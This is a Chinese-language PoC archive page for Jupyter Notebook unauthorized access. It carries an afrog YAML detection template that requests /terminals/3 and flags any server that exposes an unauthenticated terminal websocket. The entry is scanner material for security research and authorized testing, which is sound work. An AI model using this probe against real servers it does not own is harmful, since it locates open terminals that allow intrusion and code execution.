---
title: 'jupyter-notebook-unauthorized-access: Jupyter Notebook Unauthorized Access'
cve: ''
severity: 高危
type: ''
vendor: jupyter
product: Jupyter Notebook
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/unauthorized/jupyter-notebook-unauthorized-access.yaml
biupoc_url: https://poc.biu.life/ti/0lv_MvdKozkI3nBKtzSgyoHDB6oJxnH7wxC5_a2gZe87xs8SAV4b-CPFwS7QphNdy6dgeuR0K8hRCdsto1TjFq4kGNgJ9hXQf8w65ew
references:
- https://github.com/vulhub/vulhub/blob/master/jupyter/notebook-rce/README.md
- https://nvd.nist.gov/vuln/detail/CVE-2024-28179
- https://thehackernews.com/2024/11/hackers-hijack-unsecured-jupyter.html
- https://www.invicti.com/web-application-vulnerabilities/jupyter-notebook-publicly-accessible
- https://www.darkreading.com/cloud-security/jupyter-notebook-cloud-credential-theft
- https://cyberscoop.com/misconfigured-jupyter-notebooks-uefa-champions-league-streaming/
- https://blog.jupyter.org/security-release-jupyter-notebook-4-3-1-808e1f3bb5e2
- https://www.northit.co.uk/cve/2022/24758
- https://github.com/advisories/GHSA-rch3-82jr-f9w9
- https://vulhub.org/environments?tag=Auth%20Bypass
---

# jupyter-notebook-unauthorized-access: Jupyter Notebook Unauthorized Access

> 数据来源：[BiuPoC](https://poc.biu.life/ti/0lv_MvdKozkI3nBKtzSgyoHDB6oJxnH7wxC5_a2gZe87xs8SAV4b-CPFwS7QphNdy6dgeuR0K8hRCdsto1TjFq4kGNgJ9hXQf8w65ew) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Jupyter Notebook
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Jupyter Notebook Unauthorized Access

## PoC

```yaml
id: jupyter-notebook-unauthorized-access

info:
  name: Jupyter Notebook Unauthorized Access
  author: bufsnake
  severity: high
  verified: false
  description: |-
    Jupyter Notebook Unauthorized Access
  tags: jupyter,notebook,unauth
  created: 2023/07/07

rules:
  r0:
    request:
      method: GET
      path: /terminals/3
    expression: response.status == 200 && response.body.bcontains(b"terminals/websocket") && !response.body.bcontains(b"Password:")
expression: r0()
```

独立文件：[`pocs/2025/2025_jupyter-notebook-unauthorized-access-jupyter-notebook-unauthorized-access.yaml`](../../pocs/2025/2025_jupyter-notebook-unauthorized-access-jupyter-notebook-unauthorized-access.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/unauthorized/jupyter-notebook-unauthorized-access.yaml
- https://github.com/vulhub/vulhub/blob/master/jupyter/notebook-rce/README.md
- https://nvd.nist.gov/vuln/detail/CVE-2024-28179
- https://thehackernews.com/2024/11/hackers-hijack-unsecured-jupyter.html
- https://www.invicti.com/web-application-vulnerabilities/jupyter-notebook-publicly-accessible
- https://www.darkreading.com/cloud-security/jupyter-notebook-cloud-credential-theft
- https://cyberscoop.com/misconfigured-jupyter-notebooks-uefa-champions-league-streaming/
- https://blog.jupyter.org/security-release-jupyter-notebook-4-3-1-808e1f3bb5e2
- https://www.northit.co.uk/cve/2022/24758
- https://github.com/advisories/GHSA-rch3-82jr-f9w9
- https://vulhub.org/environments?tag=Auth%20Bypass
